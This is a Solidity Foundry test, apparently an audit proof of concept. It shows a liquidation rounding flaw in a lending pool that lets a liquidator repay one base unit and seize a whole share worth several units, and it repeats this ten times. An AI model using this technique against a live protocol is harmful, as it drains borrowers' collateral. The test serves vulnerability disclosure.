// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.34;

import {console2} from "forge-std/console2.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

import {PoCBase} from "./PoCBase.t.sol";
import {IPool} from "src/pool/interfaces/IPool.sol";

/// @notice Shows that `CollateralisableBorrowablePool._seizeCollateral` burns
///         `previewWithdraw(assets)` shares (rounded up), while
///         `TargetHealthLiquidationEngine` validates and decrements the loan's
///         collateral in *asset* units. Once the share price is above one, a
///         request for one base unit of collateral seizes a whole share worth
///         `floor(k)` base units, so the liquidator is paid far more than the
///         configured bonus.
contract ShareRoundingLiquidationPoC is PoCBase {
    /// @dev Bob posts USDC collateral in the same (borrowable) pool he borrows from,
    ///      then interest is accrued until the share price is well above one.
    function _setUpSamePoolLoanAtHighSharePrice() internal {
        usdc.mint(bob, 10_000e6);

        // Bob's collateral is the pool's own escrowed shares.
        _depositCollateral(bob, usdcPool, 10_000e6);

        // 85% utilisation: 19% APR initially, rising as debt grows.
        _borrow(bob, usdcPool, 8_500e6);

        // No pool operation for ten years, so the stored 19% rate compounds
        // unchanged. Debt goes from 8,500 to ~56,900 USDC; total supply stays at
        // 10,000 shares (plus later fee shares), so k rises well above 5.
        _skip(10 * 365 days);
    }

    function test_singleBaseUnitSeizesWholeShareAboveEntitlement() public {
        _setUpSamePoolLoanAtHighSharePrice();

        assertTrue(_isLiquidatable(bob));

        uint256 sharePrice = usdcPool.convertToAssets(1); // assets per share, base units
        uint256 sharesForOneUnit = usdcPool.previewWithdraw(1);

        console2.log("sharePrice (assets per whole share)", sharePrice);
        console2.log("shares burned for a 1-unit seizure", sharesForOneUnit);

        // The whole point: one base unit of *assets* is settled as one whole share.
        assertEq(sharesForOneUnit, 1, "one base unit must round up to one share");
        assertGt(sharePrice, 1, "share must be worth more than one base unit");

        uint256 carolSharesBefore = usdcPool.balanceOf(carol);
        uint256 carolUsdcBefore = usdc.balanceOf(carol);

        // Carol repays one base unit of the same pool's debt and requests one
        // base unit of that pool's collateral.
        _liquidate(carol, bob, IPool(address(usdcPool)), 1, IPool(address(usdcPool)), 1);

        // Carol lost exactly one base unit of USDC...
        assertEq(usdc.balanceOf(carol), carolUsdcBefore - 1, "repayment");
        // ...and gained one whole pool share.
        assertEq(usdcPool.balanceOf(carol), carolSharesBefore + 1, "share seized");

        // The share is redeemable for `sharePrice` base units, i.e. Carol was
        // paid `sharePrice` per base unit repaid. The engine's configured max
        // bonus on this pool is 5%, so anything above 1.05 is a leak.
        assertGt(sharePrice, 1 + (1 * USDC_MAX_BONUS) / 1e4, "effective bonus above configured max");
        console2.log("Carol paid 1 base unit and received a share worth", sharePrice);
        console2.log("effective bonus %", ((sharePrice - 1) * 1e4) / 1);
        console2.log("configured max bonus %", USDC_MAX_BONUS);
    }

    /// @dev The same request is repeatable: each call takes one whole share for
    ///      one base unit, and the engine keeps projecting a large remainder.
    function test_roundingSeizureIsRepeatable() public {
        _setUpSamePoolLoanAtHighSharePrice();

        uint256 carolSharesBefore = usdcPool.balanceOf(carol);
        uint256 bobAssetsBefore = usdcPool.collateralOf(bob);
        uint256 sharePrice = usdcPool.convertToAssets(1);

        for (uint256 i; i < 10; ++i) {
            assertTrue(_isLiquidatable(bob));
            _liquidate(carol, bob, IPool(address(usdcPool)), 1, IPool(address(usdcPool)), 1);
        }

        // Ten whole shares seized for ten base units.
        assertEq(usdcPool.balanceOf(carol), carolSharesBefore + 10, "ten shares seized");
        // Each seized share is worth `sharePrice`, so Bob's collateral value fell
        // by roughly `10 * sharePrice`, not the ten units the engine projected.
        assertLt(usdcPool.collateralOf(bob), bobAssetsBefore - 10 * sharePrice / 2, "engine understates seizure");
        console2.log("value taken vs value paid", (10 * sharePrice) / 1);
    }
}
